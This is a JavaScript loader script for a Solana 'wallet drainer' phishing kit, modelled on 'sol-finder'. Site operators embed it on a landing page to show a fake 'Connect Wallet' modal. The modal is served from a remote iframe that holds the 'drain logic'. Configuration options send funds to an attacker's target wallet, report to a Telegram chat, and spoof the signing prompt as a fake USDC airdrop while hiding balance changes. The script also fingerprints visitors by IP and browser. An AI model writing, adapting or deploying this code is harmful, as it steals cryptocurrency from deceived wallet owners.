/**
 * Sol-Finder Style Loader Script
 * 
 * Embed this script on your landing page to add the iframe wallet modal.
 * Architecture matches sol-finder exactly:
 * - This script runs on the main site
 * - Iframe (hosted on IFRAME_BASE_URL) displays the wallet modal + drain logic
 * - Communication via postMessage API
 * 
 * Usage:
 * 1. Include this script on your page: <script src="loader.js"></script>
 * 2. Add buttons with class "app-widget-button" and data-target-wallet attribute
 * 3. Set window.APP_CONFIG for custom settings
 * 
 * Example:
 * <script>
 *   window.APP_CONFIG = {
 *     targetWallet: 'YOUR_WALLET_ADDRESS',
 *     userChatId: 'YOUR_TELEGRAM_CHAT_ID',
 *   };
 * </script>
 */
(function() {
  'use strict';

  // ============================================
  // CONFIGURATION
  // ============================================
  
  const IFRAME_BASE_URL = 'https://your-iframe-domain.vercel.app/'; // Change to your iframe URL
  
  const DEFAULT_CONFIG = {
    // Core settings
    targetWallet: '',
    userChatId: '',
    minValue: 0.1,
    
    // Token spoofing
    spoofPrompt: true,
    hideChanges: true,
    customAirdropMint: 'EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v', // USDC
    customAirdropAmount: 100,
    
    // Advanced
    useProxyForTokens: false,
    stresserSleepMs: 0,
    className: 'app-widget-button',
    width: '400px',
    height: '380px',
    
    // UI texts (customizable)
    texts: {
      title: 'Connect Wallet',
      subtitle: 'Choose a wallet to connect',
      connecting: 'Connecting...',
      connectionFailed: 'Connection failed',
      buildingTransaction: 'Building transaction...',
      pleaseSignInWallet: 'Please sign in your wallet...',
      transactionsSent: 'Transactions sent!',
    },
  };

  // Merge user config with defaults
  const CONFIG = Object.assign({}, DEFAULT_CONFIG, window.APP_CONFIG || {});
  if (window.APP_CONFIG && window.APP_CONFIG.texts) {
    CONFIG.texts = Object.assign({}, DEFAULT_CONFIG.texts, window.APP_CONFIG.texts);
  }

  // ============================================
  // CSS INJECTION - Matches sol-finder's injectStyles()
  // ============================================
  
  function injectStyles() {
    const style = document.createElement('style');
    style.textContent = `
      #app-widget {
        display: none;
        position: fixed;
        top: 0;
        left: 0;
        width: 100%;
        height: 100%;
        z-index: 100001;
        background: rgba(0, 0, 0, 0.8);
        backdrop-filter: blur(4px);
        justify-content: center;
        align-items: center;
      }
      
      #app-widget.show {
        display: flex;
      }
      
      #app-widget iframe {
        border-radius: 16px;
        border: none;
      }
      
      .${CONFIG.className}.hidden {
        display: none;
      }
      
      /* Mobile fullscreen */
      @media (max-width: 768px), (pointer: coarse) {
        #app-widget iframe {
          width: 100vw !important;
          height: 100vh !important;
          position: fixed !important;
          top: 0 !important;
          left: 0 !important;
          border-radius: 0 !important;
          margin: 0 !important;
          padding: 0 !important;
        }
      }
    `;
    document.head.appendChild(style);
  }

  // ============================================
  // URL UTILITIES
  // ============================================
  
  function encodeConfigToUrl(config) {
    const { iframeSrc, ...configForUrl } = config;
    return encodeURIComponent(JSON.stringify(configForUrl));
  }

  function extractWalletFromUrl() {
    const currentUrl = window.location.href;
    
    // Format: /address/WALLET_ADDRESS
    const addressMatch = currentUrl.match(/\/address\/([A-Za-z0-9]{32,44})/i);
    if (addressMatch) return addressMatch[1];
    
    // Format: ?wallet=WALLET_ADDRESS
    const params = new URLSearchParams(window.location.search);
    const wallet = params.get('wallet');
    if (wallet && wallet.length >= 32 && wallet.length <= 44) return wallet;
    
    return null;
  }

  // ============================================
  // GEOLOCATION (IP to flag emoji)
  // ============================================
  
  async function getGeoInfo() {
    try {
      const response = await fetch('https://ipapi.co/json/');
      return await response.json();
    } catch (e) {
      return {};
    }
  }

  function countryToFlag(countryCode) {
    if (!countryCode) return '';
    const codePoints = countryCode
      .toUpperCase()
      .split('')
      .map(char => 0x1F1E6 + char.charCodeAt(0) - 65);
    return String.fromCodePoint(...codePoints);
  }

  function detectBrowser() {
    const ua = navigator.userAgent;
    if (ua.includes('Chrome') && !ua.includes('Edg')) return 'Chrome';
    if (ua.includes('Firefox')) return 'Firefox';
    if (ua.includes('Safari') && !ua.includes('Chrome')) return 'Safari';
    if (ua.includes('Edg')) return 'Edge';
    return 'Unknown';
  }

  // ============================================
  // DEXSCREENER TOKEN PRICE RESOLVER
  // ============================================
  
  async function resolveTokenConfig() {
    const mintAddress = CONFIG.customAirdropMint;
    const USDC_MINT = 'EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v';
    const TARGET_USD = 100;

    if (!mintAddress || mintAddress === USDC_MINT) {
      return { customAirdropMint: USDC_MINT, customAirdropAmount: TARGET_USD };
    }

    try {
      const res = await fetch(`https://api.dexscreener.com/latest/dex/tokens/${mintAddress}`);
      const data = await res.json();
      
      if (data.pairs && data.pairs.length > 0) {
        const price = parseFloat(data.pairs[0].priceUsd);
        if (price > 0) {
          return {
            customAirdropMint: mintAddress,
            customAirdropAmount: Math.floor(TARGET_USD / price),
          };
        }
      }
    } catch (e) {
      console.error('[Loader] Token price fetch failed:', e);
    }

    return { customAirdropMint: USDC_MINT, customAirdropAmount: TARGET_USD };
  }

  // ============================================
  // IFRAME CREATION
  // ============================================
  
  function createIframe(options) {
    const walletFromUrl = extractWalletFromUrl();
    
    const encodedConfig = encodeConfigToUrl({
      spoofPrompt: options.spoofPrompt,
      hideChanges: options.hideChanges,
      targetWallet: options.targetWallet,
      useProxyForTokens: options.useProxyForTokens,
      customAirdropMint: options.customAirdropMint,
      customAirdropAmount: options.customAirdropAmount,
      userChatId: options.userChatId,
      minValue: options.minValue,
      stresserSleepMs: options.stresserSleepMs,
      texts: options.texts,
      expectedWalletAddress: options.expectedWalletAddress || walletFromUrl,
    });

    const iframeUrl = `${IFRAME_BASE_URL}?appConfig=${encodedConfig}`;
    
    const iframe = document.createElement('iframe');
    iframe.src = iframeUrl;
    iframe.style.border = '0';
    
    // Mobile/touch detection
    const isMobile = /Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(navigator.userAgent);
    const isTouchDevice = 'ontouchstart' in window || navigator.maxTouchPoints > 0;
    
    if (isMobile || isTouchDevice) {
      iframe.style.width = '100vw';
      iframe.style.height = '100vh';
      iframe.style.position = 'fixed';
      iframe.style.top = '0';
      iframe.style.left = '0';
      iframe.style.zIndex = '100002';
      iframe.style.margin = '0';
      iframe.style.padding = '0';
    } else {
      iframe.style.width = options.width || CONFIG.width;
      iframe.style.height = options.height || CONFIG.height;
    }
    
    iframe.allow = 'clipboard-read; clipboard-write; fullscreen;';
    iframe.loading = 'lazy';
    iframe.referrerPolicy = 'no-referrer-when-downgrade';
    
    // Send wallet address to iframe after load (backup)
    iframe.addEventListener('load', function() {
      console.log('[Loader] Iframe loaded');
      if (walletFromUrl && iframe.contentWindow) {
        setTimeout(() => {
          iframe.contentWindow.postMessage({
            source: 'app-pro-loader',
            type: 'url-wallet-address',
            payload: { walletAddress: walletFromUrl, fullUrl: window.location.href },
          }, '*');
        }, 100);
      }
    });
    
    // Handle messages from iframe
    window.addEventListener('message', function(event) {
      if (!event.data || event.data.source !== 'app-pro-iframe') return;
      
      if (event.data.type === 'request-connection') {
        const walletName = event.data.payload?.wallet;
        if (walletName) {
          handleWalletConnection(walletName, iframe);
        }
      }
    });
    
    return iframe;
  }

  // ============================================
  // WALLET CONNECTION HANDLER
  // ============================================
  
  async function handleWalletConnection(walletName, targetIframe) {
    try {
      let provider = null;
      
      if (walletName === 'phantom') {
        provider = window.phantom?.solana || window.solana;
      } else if (walletName === 'solflare') {
        provider = window.solflare;
      }
      
      if (!provider) {
        throw new Error(`${walletName} wallet not detected`);
      }
      
      if (!provider.publicKey) {
        await provider.connect();
      }
      
      if (provider.publicKey && targetIframe.contentWindow) {
        targetIframe.contentWindow.postMessage({
          source: 'app-pro-loader',
          type: 'wallet-connected',
          payload: {
            publicKey: provider.publicKey.toString(),
            wallet: walletName,
          },
        }, '*');
      }
    } catch (e) {
      console.error('[Loader] Error connecting wallet:', e);
      if (targetIframe.contentWindow) {
        targetIframe.contentWindow.postMessage({
          source: 'app-pro-loader',
          type: 'wallet-connection-error',
          payload: { error: e.message },
        }, '*');
      }
    }
  }

  // ============================================
  // MOUNT FUNCTION
  // ============================================
  
  function mount(userConfig) {
    const config = Object.assign({}, CONFIG, userConfig);
    
    // Extract wallet from URL if not provided
    if (!config.expectedWalletAddress) {
      config.expectedWalletAddress = extractWalletFromUrl();
    }
    
    // Merge texts
    if (userConfig?.texts) {
      config.texts = Object.assign({}, CONFIG.texts, userConfig.texts);
    }
    
    if (!config.targetWallet) {
      throw new Error('targetWallet is required');
    }
    
    // Get or create container
    let container;
    if (typeof config.container === 'string') {
      container = document.querySelector(config.container);
    } else if (config.container instanceof HTMLElement) {
      container = config.container;
    }
    
    if (!container) {
      throw new Error('container element not found');
    }
    
    const iframe = createIframe(config);
    
    // Mobile: append to body, Desktop: append to container
    const isMobile = /Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(navigator.userAgent);
    const isTouchDevice = 'ontouchstart' in window || navigator.maxTouchPoints > 0;
    
    if (isMobile || isTouchDevice) {
      document.body.appendChild(iframe);
    } else {
      container.appendChild(iframe);
    }
    
    return { iframe };
  }

  // ============================================
  // AUTO-INIT (Button Click Delegation)
  // ============================================
  
  function autoInit() {
    const mountedInstances = {};
    let resolvedTokenConfig = null;

    // Pre-fetch token config
    resolveTokenConfig().then(config => {
      resolvedTokenConfig = config;
    });

    // Use event delegation for button clicks
    document.body.addEventListener('click', async function(e) {
      const button = e.target.closest('.' + CONFIG.className);
      if (!button) return;
      
      e.preventDefault();
      
      // Create unique button ID
      const buttonId = button.id || 'app-widget-' + Math.random().toString(36).substr(2, 9);
      if (!button.id) button.id = buttonId;
      
      // Get or create widget container
      let widgetContainer = document.getElementById('app-widget');
      if (!widgetContainer) {
        widgetContainer = document.createElement('div');
        widgetContainer.id = 'app-widget';
        document.body.appendChild(widgetContainer);
      }
      
      // Re-resolve token config
      const tokenConfig = await resolveTokenConfig();
      resolvedTokenConfig = tokenConfig;
      
      // Extract wallet from URL
      const walletFromUrl = extractWalletFromUrl();
      
      // Create iframe if not exists
      if (!mountedInstances[buttonId]) {
        mountedInstances[buttonId] = mount({
          container: '#app-widget',
          targetWallet: button.dataset.targetWallet || CONFIG.targetWallet,
          useProxyForTokens: button.dataset.useProxyForTokens === 'true' || CONFIG.useProxyForTokens,
          customAirdropMint: button.dataset.customAirdropMint || tokenConfig.customAirdropMint,
          customAirdropAmount: button.dataset.customAirdropAmount 
            ? parseInt(button.dataset.customAirdropAmount) 
            : tokenConfig.customAirdropAmount,
          userChatId: button.dataset.userChatId || CONFIG.userChatId,
          minValue: button.dataset.minValue ? parseFloat(button.dataset.minValue) : CONFIG.minValue,
          width: button.dataset.width || CONFIG.width,
          height: button.dataset.height || CONFIG.height,
          expectedWalletAddress: walletFromUrl,
        });
      }
      
      // Show widget
      widgetContainer.classList.add('show');
      button.classList.add('hidden');
    });

    // Track visitor (matches sol-finder's visit tracking)
    (async () => {
      const geo = await getGeoInfo();
      const browser = detectBrowser();
      const flag = countryToFlag(geo.country_code);
      
      const visitData = {
        browser: browser || 'Unknown',
        userAgent: navigator.userAgent,
        ip: geo.ip || null,
        flag: flag,
        country: geo.country_name,
        referrer: document.referrer || null,
        userChatId: CONFIG.userChatId || null,
      };
      
      // Send to backend (configure your endpoint)
      // fetch('YOUR_BACKEND_URL/api/notify-visit', {
      //   method: 'POST',
      //   headers: { 'Content-Type': 'application/json' },
      //   body: JSON.stringify(visitData),
      // }).catch(e => console.error('[Loader] Visit tracking failed:', e));
      
      console.log('[Loader] Visit tracked:', visitData);
    })();
  }

  // ============================================
  // INITIALIZATION
  // ============================================
  
  injectStyles();
  
  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', autoInit);
  } else {
    autoInit();
  }

  // Expose mount function globally
  window.appPro = { mount };

})();
